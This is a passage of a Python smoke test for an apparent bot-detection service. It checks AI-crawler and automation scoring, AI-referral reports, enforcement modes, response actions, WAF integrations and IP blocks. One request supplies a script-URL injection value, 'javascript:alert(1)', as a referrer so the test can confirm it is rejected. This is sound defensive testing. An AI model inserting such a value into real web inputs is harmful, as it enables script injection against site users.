            "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
        )
        raw_request(base, "/ai-test-page?ref=abc", headers={"User-Agent": ai_gptbot_ua})
        raw_request(base, "/ai-extended-page", headers={"User-Agent": ai_google_extended_ua})
        raw_request(base, "/ai-diffbot-page", headers={"User-Agent": ai_diffbot_ua})
        raw_request(base, "/ai-curl-page", headers={
            "User-Agent": ai_curl_ua,
            "Referer": "https://example.com/start",
        })
        raw_request(base, "/ai-edge-ref-page", headers={
            "User-Agent": ai_browser_ua,
            "Accept": "text/html",
            "Sec-CH-UA": '"Chromium";v="131", "Google Chrome";v="131"',
            "Referer": "https://chatgpt.com/",
        })

        status, payload = request(
            base, "/api/v1/admin/edge/requests?limit=100", token=tokens[0]
        )
        assert status == 200, (status, payload)
        edge_rows = payload["requests"]
        ai_gptbot_row = next(item for item in edge_rows
                             if item["userAgent"] == ai_gptbot_ua)
        assert ai_gptbot_row["aiScraperName"] == "GPTBot", ai_gptbot_row
        assert ai_gptbot_row["aiScraperCategory"] == "training_crawler", ai_gptbot_row
        assert ai_gptbot_row["aiScraperScore"] == 90, ai_gptbot_row
        assert ai_gptbot_row["aiScraperConfidence"] == 0.95, ai_gptbot_row
        extended_row = next(item for item in edge_rows
                            if item["userAgent"] == ai_google_extended_ua)
        assert extended_row["aiScraperName"] == "Google-Extended", extended_row
        assert extended_row["aiScraperScore"] == 85, extended_row
        diffbot_row = next(item for item in edge_rows
                           if item["userAgent"] == ai_diffbot_ua)
        assert diffbot_row["aiScraperName"] == "Diffbot", diffbot_row
        assert diffbot_row["aiScraperCategory"] == "commercial_scraper", diffbot_row
        assert diffbot_row["aiScraperScore"] == 75, diffbot_row
        curl_row = next(item for item in edge_rows
                        if item["userAgent"] == ai_curl_ua)
        assert curl_row["aiScraperName"] == "cURL", curl_row
        assert curl_row["aiScraperScore"] == 45, curl_row
        edge_ref_row = next(item for item in edge_rows
                            if item["path"] == "/ai-edge-ref-page")
        assert edge_ref_row["llmPlatform"] == "ChatGPT", edge_ref_row
        assert edge_ref_row["llmCategory"] == "ai_assistant", edge_ref_row
        assert edge_ref_row["llmReferralSignal"] == "referer", edge_ref_row

        # Likely referrals: assistant page fetch before a direct visit; ignored when
        # the session is reported as a bot or when two assistants fetched the page.
        raw_request(base, "/ai-landing", headers={"User-Agent": chatgpt_user_ua})
        status, payload = request(base, "/api/v1/bot/heartbeat", "POST", {
            "sessionId": "smokeLikelyRef01", "page": "/ai-landing",
            "landingPath": "/ai-landing",
        })
        assert status == 200 and payload["aiPlatform"] == "", (status, payload)
        assert payload["likelyPlatform"] == "ChatGPT", (status, payload)
        raw_request(base, "/ai-bot-landing", headers={"User-Agent": claude_user_ua})
        status, payload = request(base, "/api/v1/bot/heartbeat", "POST", {
            "sessionId": "smokeLikelyBot001", "page": "/ai-bot-landing",
            "landingPath": "/ai-bot-landing",
        })
        assert status == 200 and payload["likelyPlatform"] == "Claude", (status, payload)
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeLikelyBot001", "phase": "initial",
            "page": "/ai-bot-landing", "flags": ["webdriver"],
        })
        assert status == 200 and payload["score"] == 40, (status, payload)
        raw_request(base, "/ai-two-fetch", headers={"User-Agent": chatgpt_user_ua})
        raw_request(base, "/ai-two-fetch", headers={"User-Agent": claude_user_ua})
        status, payload = request(base, "/api/v1/bot/heartbeat", "POST", {
            "sessionId": "smokeLikelyTwo01", "page": "/ai-two-fetch",
            "landingPath": "/ai-two-fetch",
        })
        assert status == 200 and payload["aiPlatform"] == "", (status, payload)
        assert payload["likelyPlatform"] == "", (status, payload)

        # Bot detections: named plugin flags, zero-point wrapped flags, vision flags,
        # named agents, form analysis points, and LLM referral metadata.
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000001", "phase": "initial", "page": "/ai-bot-page",
            "flags": ["wrapped_fetch", "wrapped_xhr"],
            "signals": {"aiBrowserPlugins": {"plugins": [], "observations": {
                "wrapped_fetch": True, "wrapped_xhr": True}}},
        })
        assert status == 200 and payload["score"] == 0, (status, payload)
        assert payload["form_analysis_score"] == 0, (status, payload)
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000002", "phase": "initial", "page": "/ai-plugins",
            "flags": ["claude_extension", "chatgpt_extension", "monica_extension",
                      "wrapped_fetch"],
            "referrerOrigin": "https://chatgpt.com/",
            "landingPath": "/ai-plugins?utm_source=chatgpt.com",
            "signals": {"userAgent": "Mozilla/5.0", "aiBrowserPlugins": {
                "plugins": ["claude", "chatgpt", "monica"],
                "observations": {"wrapped_fetch": True, "wrapped_xhr": False}}},
        })
        assert status == 200 and payload["score"] == 40, (status, payload)
        assert payload["automation"] == "likely_automated", payload
        assert payload["ai_platform"] == "ChatGPT", payload
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000003", "phase": "initial", "page": "/ai-precedence",
            "flags": ["claude_extension"],
            "referrerOrigin": "https://example.com/post",
            "landingPath": "/ai-precedence?utm_source=chatgpt.com",
        })
        assert status == 200 and payload["score"] == 15, (status, payload)
        assert payload["ai_platform"] == "", payload
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000004", "phase": "initial", "page": "/ai-utm",
            "flags": ["claude_extension"],
            "landingPath": "/ai-utm?utm_source=chatgpt.com",
        })
        assert status == 200 and payload["ai_platform"] == "ChatGPT", (status, payload)
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000005", "phase": "initial", "page": "/ai-agent",
            "flags": ["automation_framework"],
            "signals": {"automationAgent": "browser-use", "automation": ["agent mark"]},
        })
        assert status == 200 and payload["score"] == 35, (status, payload)
        assert payload["agent"] == "browser-use" and payload["automation"] == "automated", payload
        for vision_session, vision_flag, vision_score in (
            ("smokeAiBot0000006", "ghost_clicks", 45),
            ("smokeAiBot0000007", "instant_clicks", 30),
            ("smokeAiBot0000011", "clicks_no_pre_movement", 25),
        ):
            status, payload = request(base, "/api/v1/bot/detect", "POST", {
                "sessionId": vision_session, "phase": "behavioral", "page": "/ai-vision",
                "flags": [vision_flag],
                "signals": {"behavior": {"clickAnalysis": {
                    "ghostClicks": 2 if vision_flag == "ghost_clicks" else 0,
                    "ghostClickRatio": 1.0 if vision_flag == "ghost_clicks" else 0,
                    "instantClicks": 1 if vision_flag == "instant_clicks" else 0,
                    "noPreMovement": 1 if vision_flag == "clicks_no_pre_movement" else 0}}},
            })
            assert status == 200 and payload["score"] == vision_score, (vision_flag, payload)
        form_payload = {
            "sessionId": "smokeAiBot0000008", "phase": "behavioral", "page": "/ai-form",
            "flags": ["wrapped_fetch"],
            "signals": {"behavior": {"formAnalysis": {
                "suspiciousFields": [
                    {"id": "email", "reason": "content_without_keyboard",
                     "contentLength": 12, "confidence": 0.9},
                    {"id": "name", "reason": "content_without_keyboard",
                     "contentLength": 5, "confidence": 0.9},
                    {"id": "notes", "reason": "high_dom_manipulation_ratio",
                     "contentLength": 10, "confidence": 0.75},
                    {"id": "notes", "reason": "abnormal_keydown_keyup_ratio",
                     "contentLength": 10, "confidence": 0.8},
                ],
                "totalDomManipulations": 3, "totalFields": 3, "filledFields": 3,
            }}},
        }
        status, payload = request(base, "/api/v1/bot/detect", "POST", form_payload)
        assert status == 200, (status, payload)
        assert payload["flags_score"] == 0 and payload["form_analysis_score"] == 100, payload
        assert payload["score"] == 100 and payload["automation"] == "automated", payload
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000009", "phase": "behavioral", "page": "/ai-form-small",
            "flags": [],
            "signals": {"behavior": {"formAnalysis": {
                "suspiciousFields": [{"id": "email", "reason": "content_without_keyboard",
                                     "contentLength": 5, "confidence": 0.9}],
                "totalDomManipulations": 1}}},
        })
        assert status == 200 and payload["form_analysis_score"] == 40, (status, payload)
        assert payload["score"] == 40, payload
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000010", "phase": "initial", "page": "/ai-scanner",
            "flags": ["ai_crawler"],
            "referrerOrigin": "https://chatgpt.com/",
            "signals": {"userAgent": ai_gptbot_ua},
        })
        assert status == 200 and payload["score"] == 50, (status, payload)
        assert payload["ai_scraper_name"] == "GPTBot", payload
        assert payload["ai_scraper_score"] == 85, payload
        status, payload = request(base, "/api/v1/bot/detect", "POST", {
            "sessionId": "smokeAiBot0000012", "phase": "initial", "page": "/ai-bad-ref",
            "flags": [], "referrerOrigin": "javascript:alert(1)",
        })
        assert status == 400, (status, payload)

        # AI reports and detection filters.
        status, summary_ai = request(
            base, "/api/v1/admin/ai/summary?period=30d", token=tokens[0]
        )
        assert status == 200, (status, summary_ai)
        category_keys = [item["key"] for item in summary_ai["categories"]]
        assert category_keys == [
            "ai_scrapers", "ai_browser_plugins", "ai_agents", "vision_ai",
            "llm_referrals", "ai_tools", "suspicious_signals",
        ], category_keys
        categories_by_key = {item["key"]: item for item in summary_ai["categories"]}
        assert categories_by_key["ai_scrapers"]["needsServerSensor"] is True, summary_ai["categories"]
        assert categories_by_key["ai_scrapers"]["count"] >= 4, summary_ai["categories"]
        assert categories_by_key["ai_browser_plugins"]["count"] >= 3, summary_ai["categories"]
        assert categories_by_key["ai_agents"]["count"] >= 1, summary_ai["categories"]
        assert categories_by_key["vision_ai"]["count"] >= 3, summary_ai["categories"]
        assert categories_by_key["llm_referrals"]["count"] >= 4, summary_ai["categories"]
        assert categories_by_key["ai_tools"]["count"] >= 2, summary_ai["categories"]
        assert categories_by_key["suspicious_signals"]["count"] >= 1, summary_ai["categories"]
        plugins_summary = {item["flag"]: item for item in summary_ai["browserPlugins"]["plugins"]}
        assert plugins_summary["claude_extension"]["points"] == 15, plugins_summary
        assert plugins_summary["chatgpt_extension"]["detections"] >= 1, plugins_summary
        assert plugins_summary["wrapped_fetch"]["points"] == 0, plugins_summary
        assert summary_ai["browserPlugins"]["observations"][0]["detections"] >= 1, summary_ai
        assert any(item["agent"] == "browser-use" for item in summary_ai["agents"]["counts"]), summary_ai["agents"]
        assert summary_ai["vision"]["formAnalysisDetections"] >= 2, summary_ai["vision"]
        assert summary_ai["vision"]["reasonCounts"]["content_without_keyboard"] >= 2, summary_ai["vision"]
        assert summary_ai["totals"]["likelyReferrals"] >= 1, summary_ai["totals"]
        assert summary_ai["totals"]["crawlToReferralLabel"] != "—", summary_ai["totals"]

        status, scrapers_ai = request(
            base, "/api/v1/admin/ai/scrapers?period=30d", token=tokens[0]
        )
        assert status == 200, (status, scrapers_ai)
        registry = {item["name"]: item for item in scrapers_ai["registry"]}
        for scraper_name, base_score in (
            ("GPTBot", 85), ("ClaudeBot", 85), ("CCBot", 80), ("OAI-SearchBot", 80),
            ("Googlebot", 30), ("Python Requests", 55), ("cURL", 45), ("Diffbot", 70),
        ):
            assert scraper_name in registry, scraper_name
            assert registry[scraper_name]["baseScore"] == base_score, (scraper_name, registry[scraper_name])
        assert registry["GPTBot"]["observedRequests"] >= 1, registry["GPTBot"]
        assert registry["Diffbot"]["forged"] >= 0 and registry["Diffbot"]["proven"] >= 0, registry["Diffbot"]
        assert any(item["path"] == "/ai-test-page" for item in scrapers_ai["crawledPages"]), scrapers_ai["crawledPages"]

        status, referrals_ai = request(
            base, "/api/v1/admin/ai/referrals?period=30d", token=tokens[0]
        )
        assert status == 200, (status, referrals_ai)
        assert referrals_ai["totalReferrals"] >= 4, referrals_ai
        assert referrals_ai["likelyTotal"] >= 1, referrals_ai
        referral_platforms = {item["platform"]: item for item in referrals_ai["platforms"]}
        assert referral_platforms["ChatGPT"]["referrals"] >= 1, referral_platforms
        assert referral_platforms["ChatGPT"]["likely"] >= 1, referral_platforms
        assert referral_platforms["Perplexity"]["category"] == "ai_search", referral_platforms
        assert referral_platforms["Gemini"]["referrals"] >= 1, referral_platforms
        assert referral_platforms["Claude"]["referrals"] >= 1, referral_platforms
        assert "likely" not in referral_platforms["Claude"] or referral_platforms["Claude"]["likely"] == 0, referral_platforms["Claude"]
        assert sum(item["referrals"] for item in referrals_ai["platforms"]) == referrals_ai["totalReferrals"], referrals_ai
        assert referrals_ai["daily"] and referrals_ai["daily"][-1]["referrals"] >= 4, referrals_ai["daily"]
        assert any(item["path"] == "/ai-landing" and item["likely"] >= 1
                   for item in referrals_ai["topLandingPages"]), referrals_ai["topLandingPages"]
        assert any("chatgpt.com" in item["domains"]
                   for item in referrals_ai["supportedPlatforms"]), referrals_ai["supportedPlatforms"]

        status, traffic_ai = request(
            base, "/api/v1/admin/ai/traffic?period=30d", token=tokens[0]
        )
        assert status == 200, (status, traffic_ai)
        assert traffic_ai["aiCrawls"] >= 3, traffic_ai
        assert traffic_ai["aiReferrals"] == referrals_ai["totalReferrals"], traffic_ai
        assert traffic_ai["likelyReferrals"] == referrals_ai["likelyTotal"], traffic_ai
        assert traffic_ai["crawlToReferral"] is not None, traffic_ai
        assert traffic_ai["crawlToReferralLabel"] != "—", traffic_ai
        operators = {item["operator"]: item for item in traffic_ai["operators"]}
        assert operators["OpenAI"]["crawls"] >= 1, operators
        assert operators["OpenAI"]["referrals"] >= 1, operators
        assert operators["Anthropic"]["referrals"] >= 1, operators
        assert operators["Perplexity"]["crawls"] >= 0, operators

        status, bot_detections_ai = request(
            base, "/api/v1/admin/ai/detections?source=bot_scanner&limit=200", token=tokens[0]
        )
        assert status == 200, (status, bot_detections_ai)
        bot_rows = bot_detections_ai["detections"]
        assert bot_rows and all(item["source"] == "bot_scanner" for item in bot_rows), bot_rows[:1]
        form_row = next(item for item in bot_rows
                        if item["sessionId"] == "smokeAiBot0000008")
        assert form_row["score"] == 100 and form_row["unified_score"] == 100, form_row
        assert form_row["score_components"]["form_analysis_score"] == 100, form_row
        assert form_row["score_components"]["bot_flags_score"] == 0, form_row
        assert form_row["metadata"]["triggers"] == ["wrapped_fetch"], form_row["metadata"]
        assert len(form_row["metadata"]["behavior"]["formAnalysis"]["suspiciousFields"]) == 4, form_row
        referral_row = next(item for item in bot_rows
                            if item["sessionId"] == "smokeAiBot0000002")
        assert referral_row["metadata"]["is_llm_referral"] == "true", referral_row["metadata"]
        assert referral_row["metadata"]["llm_platform"] == "ChatGPT", referral_row["metadata"]
        assert referral_row["metadata"]["llm_category"] == "ai_assistant", referral_row["metadata"]
        assert referral_row["metadata"]["llm_referral_signal"] == "referer", referral_row["metadata"]
        assert referral_row["metadata"]["aiBrowserPlugins"]["plugins"] == ["claude", "chatgpt", "monica"], referral_row
        assert referral_row["metadata"]["aiBrowserPlugins"]["observations"]["wrapped_fetch"] is True, referral_row
        precedence_row = next(item for item in bot_rows
                              if item["sessionId"] == "smokeAiBot0000003")
        assert precedence_row["is_llm_referral"] is False, precedence_row
        assert precedence_row["metadata"].get("is_llm_referral") != "true", precedence_row["metadata"]
        utm_row = next(item for item in bot_rows if item["sessionId"] == "smokeAiBot0000004")
        assert utm_row["metadata"]["is_llm_referral"] == "true", utm_row["metadata"]
        assert utm_row["metadata"]["llm_referral_signal"] == "utm_source", utm_row["metadata"]
        agent_row = next(item for item in bot_rows if item["sessionId"] == "smokeAiBot0000005")
        assert agent_row["agent"] == "browser-use", agent_row
        assert agent_row["automation"]["value"] == "automated", agent_row["automation"]
        assert agent_row["automation"]["agent"] == "browser-use", agent_row
        assert agent_row["metadata"]["automation"]["agent"] == "browser-use", agent_row["metadata"]
        wrapped_row = next(item for item in bot_rows if item["sessionId"] == "smokeAiBot0000001")
        assert wrapped_row["flags"] == ["wrapped_fetch", "wrapped_xhr"], wrapped_row
        assert wrapped_row["score"] == 0, wrapped_row
        scanner_row = next(item for item in bot_rows if item["sessionId"] == "smokeAiBot0000010")
        assert scanner_row["ai_scraper_name"] == "GPTBot", scanner_row
        assert scanner_row["score_components"]["ai_scraper_score"] == 85, scanner_row
        assert scanner_row["score_components"]["ai_scraper_confidence"] == 0.95, scanner_row
        assert scanner_row["score_components"]["ai_scraper_category"] == "training_crawler", scanner_row

        status, edge_ai = request(
            base, "/api/v1/admin/ai/detections?source=edge_worker&ai_scraper_name=GPTBot&limit=200",
            token=tokens[0],
        )
        assert status == 200, (status, edge_ai)
        assert edge_ai["detections"], edge_ai
        assert all(item["source"] == "edge_worker" and item["ai_scraper_name"] == "GPTBot"
                   for item in edge_ai["detections"]), edge_ai["detections"][:1]
        assert all(item["score_components"]["ai_scraper_score"] >= 85
                   and item["threat_category"] == "crawler" for item in edge_ai["detections"]), edge_ai["detections"][0]
        assert any(item["requested_path"] == "/ai-test-page"
                   for item in edge_ai["detections"]), edge_ai["detections"][0]
        status, auto_ai = request(
            base, "/api/v1/admin/ai/detections?automation=automated,likely_automated&limit=200",
            token=tokens[0],
        )
        assert status == 200, (status, auto_ai)
        assert auto_ai["detections"], auto_ai
        assert all(item["automation"]["value"] in ("automated", "likely_automated")
                   for item in auto_ai["detections"]), auto_ai["detections"][:1]
        assert any(item["sessionId"] == "smokeAiBot0000005" for item in auto_ai["detections"]), auto_ai
        status, named_ai = request(
            base, "/api/v1/admin/ai/detections?agent=browser-use&limit=200", token=tokens[0]
        )
        assert status == 200, (status, named_ai)
        assert named_ai["detections"] and all(item["agent"] == "browser-use" for item in named_ai["detections"]), named_ai
        with sqlite3.connect(os.path.join(data_dir, "test.sqlite")) as admin_db:
            admin_db.execute(
                "UPDATE edge_requests SET verdict = 'agent_impersonation' WHERE id = ?",
                (curl_row["id"],),
            )
            admin_db.commit()
        status, forged_ai = request(
            base, "/api/v1/admin/ai/detections?agent_impersonation=true&limit=200", token=tokens[0]
        )
        assert status == 200, (status, forged_ai)
        assert any(item["uid"] == f"edge:{curl_row['id']}" and item["agent_impersonation"] is True
                   and item["verdict"] == "agent_impersonation"
                   for item in forged_ai["detections"]), forged_ai["detections"][:3]
        assert all(item["source"] == "edge_worker" for item in forged_ai["detections"]), forged_ai["detections"][:1]
        status, heartbeat_ai = request(
            base, "/api/v1/admin/bot/heartbeats?limit=100", token=tokens[0]
        )
        assert status == 200, (status, heartbeat_ai)
        likely_heartbeat = next(item for item in heartbeat_ai["heartbeats"]
                                if item["sessionId"] == "smokeLikelyRef01")
        assert likely_heartbeat["likelyPlatform"] == "ChatGPT", likely_heartbeat
        assert likely_heartbeat["landingPage"] == "/ai-landing", likely_heartbeat

        # ---------- Response actions and enforcement ----------
        status, html_enforcement, _ = raw_request(base, "/admin/enforcement")
        assert status == 200 and 'id="view"' in html_enforcement, status
        status, html_actions, _ = raw_request(base, "/admin/response-actions")
        assert status == 200 and 'id="view"' in html_actions, status
        status, index_payload = request(base, "/api/v1")
        assert status == 200, (status, index_payload)
        assert index_payload["enforcement"]["overview"] == "/api/v1/admin/enforcement", index_payload
        assert index_payload["responseActions"]["runs"] == "/api/v1/admin/response-actions/runs", index_payload
        assert index_payload["wafIntegrations"] == "/api/v1/admin/waf-integrations", index_payload
        assert index_payload["actors"] == "/api/v1/admin/actors", index_payload
        for guarded_path in (
            "/api/v1/admin/enforcement", "/api/v1/admin/enforcement/policy",
            "/api/v1/admin/response-actions", "/api/v1/admin/waf-integrations",
            "/api/v1/admin/actors",
        ):
            status, _ = request(base, guarded_path)
            assert status == 401, (guarded_path, status)
            status, _ = request(base, guarded_path, token=tokens[1])
            assert status == 403, (guarded_path, status)

        status, overview = request(base, "/api/v1/admin/enforcement", token=tokens[0])
        assert status == 200, (status, overview)
        assert overview["mode"] == "monitor" and overview["plan"] == "trial", overview
        assert overview["organizationId"].startswith("org_"), overview
        assert overview["readiness"] and all("ok" in item for item in overview["readiness"]), overview
        assert overview["cloudflareStatus"]["rulePushes"] == "local-ledger", overview
        status, setup = request(base, "/api/v1/admin/enforcement/setup", token=tokens[0])
        assert status == 200 and setup["siteKey"].startswith("org_"), (status, setup)
        assert setup["clearance"]["cookieName"] == "klyro_edge_clearance", setup
        assert setup["clearance"]["attester"]["configured"] is False, setup
        assert [item["value"] for item in setup["plans"]] == ["free", "trial", "pro"], setup["plans"]

        status, saved = request(base, "/api/v1/admin/enforcement/mode", "PUT", {"mode": "enforce"}, tokens[0])
        assert status == 200 and saved["mode"] == "enforce", (status, saved)
        status, saved = request(base, "/api/v1/admin/enforcement/mode", "POST", {"mode": "monitor"}, tokens[0])
        assert status == 200 and saved["mode"] == "monitor", (status, saved)
        status, _ = request(base, "/api/v1/admin/enforcement/mode", "PUT", {"mode": "turbo"}, tokens[0])
        assert status == 400, status

        # Plan gate: enabled actions are refused on Free; disabled drafts are allowed.
        status, plan_body = request(base, "/api/v1/admin/enforcement/plan", "PUT", {"plan": "free"}, tokens[0])
        assert status == 200 and plan_body["plan"] == "free", (status, plan_body)
        status, _ = request(base, "/api/v1/admin/enforcement/plan", "PUT", {"plan": "gold"}, tokens[0])
        assert status == 400, status
        status, gate_body = request(base, "/api/v1/admin/response-actions", "POST", {
            "name": "Free plan probe", "trigger": "any_detection", "enabled": True,
            "actions": {"webhook": "http://127.0.0.1:9/hook"},
        }, tokens[0])
        assert status == 402 and gate_body["error"] == "upgrade_required", (status, gate_body)
        status, free_draft = request(base, "/api/v1/admin/response-actions", "POST", {
            "name": "Free plan draft", "trigger": "any_detection", "enabled": False,
            "actions": {"webhook": "http://127.0.0.1:9/hook"},
        }, tokens[0])
        assert status == 201 and free_draft["enabled"] is False, (status, free_draft)
        status, _ = request(base, "/api/v1/admin/response-actions/" + str(free_draft["id"]), "DELETE", token=tokens[0])
        assert status == 200, status
        status, plan_body = request(base, "/api/v1/admin/enforcement/plan", "PUT", {"plan": "trial"}, tokens[0])
        assert status == 200 and plan_body["plan"] == "trial", (status, plan_body)

        # Action validation.
        for invalid_action in (
            {"name": "No WAF block", "trigger": "confirmed_rotating_actor", "enabled": True, "actions": {"block_actor": True}},
            {"name": "Block actor wrong trigger", "trigger": "high_risk_detection", "enabled": True, "actions": {"block_actor": True}},
            {"name": "Email wrong trigger", "trigger": "any_detection", "enabled": True, "actions": {"email": "ops@example.com"}},
            {"name": "Bad email", "trigger": "confirmed_rotating_actor", "enabled": True, "actions": {"email": "not-an-email"}},
            {"name": "Bad webhook scheme", "trigger": "any_detection", "enabled": True, "actions": {"webhook": "ftp://example.com/hook"}},
            {"name": "No actions", "trigger": "any_detection", "enabled": True, "actions": {}},
            {"name": "Bad trigger", "trigger": "every_detection", "enabled": True, "actions": {"webhook": "http://127.0.0.1:9/hook"}},
            {"name": "Bad threshold", "trigger": "high_risk_detection", "score_threshold": 0, "enabled": True, "actions": {"webhook": "http://127.0.0.1:9/hook"}},
        ):
            status, _ = request(base, "/api/v1/admin/response-actions", "POST", invalid_action, tokens[0])
            assert status == 400, (invalid_action["name"], status)

        # WAF integrations, tests, zone checks, and manual IP blocks.
        status, cf = request(base, "/api/v1/admin/waf-integrations", "POST", {
            "provider": "cloudflare", "name": "Smoke Cloudflare", "target": "smoke.example.com",
            "zone_id": "zone-smoke", "account_id": "acct-smoke", "action": "block",
            "ip_block_duration_hours": 24, "bot_management": False,
        }, tokens[0])
        assert status == 201 and cf["providerLabel"] == "Cloudflare", (status, cf)
        assert cf["testStatus"] == "untested" and cf["ipBlockDurationHours"] == 24, cf
        status, aws = request(base, "/api/v1/admin/waf-integrations", "POST", {
            "provider": "aws_waf", "name": "Smoke AWS WAF",
            "target": "arn:aws:wafv2:us-east-1:1:regional/webacl/smoke/1",
            "region": "us-east-1", "scope": "REGIONAL", "action": "count",
            "ip_block_duration_hours": 48,
        }, tokens[0])
        assert status == 201 and aws["providerLabel"] == "AWS WAF" and aws["action"] == "count", (status, aws)
        for bad_waf in (
            {"provider": "sucuri", "name": "Bad", "target": "x"},
            {"provider": "aws_waf", "name": "Bad duration", "target": "x", "region": "us-east-1", "ip_block_duration_hours": 0},
            {"provider": "cloudflare", "name": "Bad zone", "target": ""},
        ):
            status, _ = request(base, "/api/v1/admin/waf-integrations", "POST", bad_waf, tokens[0])
            assert status == 400, (bad_waf, status)
        status, tested = request(base, "/api/v1/admin/waf-integrations/" + str(cf["id"]) + "/test", "POST", {}, tokens[0])
        assert status == 200 and tested["test"]["ok"] is True and tested["testStatus"] == "passed", (status, tested)
        status, _ = request(base, "/api/v1/admin/waf-integrations/" + str(aws["id"]) + "/zone-check", "POST", {}, tokens[0])
        assert status == 400, status
        status, zone = request(base, "/api/v1/admin/waf-integrations/" + str(cf["id"]) + "/zone-check", "POST", {}, tokens[0])
        assert status == 200, (status, zone)
        assert zone["checks"]["authenticates"]["ok"] is True, zone
        assert zone["checks"]["ja4Field"]["ok"] is False, zone
        assert "Bot Management" in zone["checks"]["ja4Field"]["detail"], zone
        assert zone["checks"]["plainRule"]["ok"] is True, zone
        assert zone["supported"]["blockActor"] is False, zone
        status, block = request(base, "/api/v1/admin/waf-integrations/" + str(cf["id"]) + "/blocks", "POST",
                                {"address": "203.0.113.7", "duration_hours": 1, "reason": "smoke"}, tokens[0])
        assert status == 201 and block["address"] == "203.0.113.7" and block["active"] is True, (status, block)
        assert block["expiresAt"] > block["createdAt"], block
        for bad_block in (
            {"address": "not-an-ip", "duration_hours": 1},
            {"address": "203.0.113.8", "duration_hours": 0},
            {"address": "203.0.113.8", "duration_hours": 9000},
        ):
            status, _ = request(base, "/api/v1/admin/waf-integrations/" + str(cf["id"]) + "/blocks", "POST", bad_block, tokens[0])
            assert status == 400, (bad_block, status)
        status, blocks = request(base, "/api/v1/admin/waf-integrations/" + str(cf["id"]) + "/blocks", token=tokens[0])
        assert status == 200 and any(item["id"] == block["id"] for item in blocks["blocks"]), (status, blocks)
        status, all_blocks = request(base, "/api/v1/admin/waf-blocks", token=tokens[0])
        assert status == 200 and any(item["id"] == block["id"] for item in all_blocks["blocks"]), (status, all_blocks)
        status, removed = request(base, "/api/v1/admin/waf-blocks/" + str(block["id"]), "DELETE", token=tokens[0])
        assert status == 200 and removed["deleted"] is True, (status, removed)
        status, blocks = request(base, "/api/v1/admin/waf-integrations/" + str(cf["id"]) + "/blocks", token=tokens[0])
        assert status == 200 and all(item["id"] != block["id"] for item in blocks["blocks"]), blocks

        webhook_events = []
        webhook_lock = threading.Lock()

        class WebhookReceiver(BaseHTTPRequestHandler):
            def do_POST(self):
                length = int(self.headers.get("Content-Length") or 0)
                raw = self.rfile.read(length)
                with webhook_lock:
                    webhook_events.append({
                        "path": self.path,
                        "headers": {key.lower(): value for key, value in self.headers.items()},
                        "raw": raw,
                        "json": json.loads(raw.decode() or "{}"),
                    })
                self.send_response(200)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, format, *args):
                pass

        receiver = ThreadingHTTPServer(("127.0.0.1", 0), WebhookReceiver)
        receiver_port = receiver.server_address[1]
        threading.Thread(target=receiver.serve_forever, daemon=True).start()
        receiver_base = "http://127.0.0.1:" + str(receiver_port)

        def wait_for(predicate, timeout=10.0, message="condition"):
            deadline = time.time() + timeout
            last = None
            while time.time() < deadline:
                last = predicate()
                if last:
                    return last
                time.sleep(0.25)
            raise AssertionError("Timed out waiting for " + message + ": " + repr(last))

        def received_events(path):
            with webhook_lock:
                return [event for event in webhook_events if event["path"] == path]

        status, rotating_action = request(base, "/api/v1/admin/response-actions", "POST", {
            "name": "Smoke rotating block", "description": "Smoke test",
            "trigger": "confirmed_rotating_actor", "enabled": True,
            "actions": {
                "block_actor": True, "block_ip": True,
                "webhook": receiver_base + "/rotating", "email": "security@example.com",
            },
        }, tokens[0])
        assert status == 201, (status, rotating_action)
        rotating_secret = rotating_action["webhook_secret"]
        assert rotating_secret and rotating_action["actions"]["block_actor"] is True, rotating_action
        assert rotating_action["actions"]["block_ip"] is True, rotating_action
        assert rotating_action["actions"]["email"] == "security@example.com", rotating_action
        rotating_action_id = rotating_action["id"]
        status, high_action = request(base, "/api/v1/admin/response-actions", "POST", {
            "name": "Smoke high risk hook", "trigger": "high_risk_detection", "score_threshold": 80,
            "enabled": True, "actions": {"webhook": receiver_base + "/detection", "block_ip": True},
        }, tokens[0])
        assert status == 201, (status, high_action)
        high_secret = high_action["webhook_secret"]
        assert high_secret, high_action
        status, listed = request(base, "/api/v1/admin/response-actions", token=tokens[0])
        assert status == 200 and listed["plan"] == "trial" and listed["wafConnected"] is True, (status, listed)
        assert listed["total"] >= 2, listed
        assert all("webhook_secret" not in item for item in listed["actions"]), listed["actions"]
        status, toggled = request(base, "/api/v1/admin/response-actions/" + str(high_action["id"]), "PATCH", {"enabled": False}, tokens[0])
        assert status == 200 and toggled["enabled"] is False, (status, toggled)
        status, toggled = request(base, "/api/v1/admin/response-actions/" + str(high_action["id"]), "PATCH", {"enabled": True}, tokens[0])
        assert status == 200 and toggled["enabled"] is True, (status, toggled)

        now_iso = "2026-12-26T00:00:00.000Z"
        with sqlite3.connect(os.path.join(data_dir, "test.sqlite")) as admin_db:
            for index in range(1, 6):
                admin_db.execute(
                    "INSERT INTO edge_requests(ip_hash, method, page_path, user_agent, agent, flags, "
                    "score, verdict, action, mode, created_at, updated_at, handshake, network_group) "
                    "VALUES(?, 'GET', '/rotating-smoke', 'RotatingScraper/1.0', '', '[]', 90, 'bot', "
                    "'block', 'enforce', ?, ?, 'ja4_smoke_rot', '198.51.100.0/24')",
                    ("smoke-rot-ip-" + str(index), now_iso, now_iso),
                )
            admin_db.execute(
                "INSERT INTO edge_requests(ip_hash, method, page_path, user_agent, agent, flags, "
                "score, verdict, action, mode, created_at, updated_at, handshake, network_group) "
                "VALUES(?, 'GET', '/high-risk-smoke', 'HighRiskScanner/1.0', '', '[]', 96, 'bot', "
                "'block', 'enforce', ?, ?, 'ja4_smoke_high', '203.0.113.0/24')",
                ("smoke-highrisk-ip", now_iso, now_iso),
            )
            admin_db.execute(
                "INSERT INTO edge_requests(ip_hash, method, page_path, user_agent, agent, flags, "
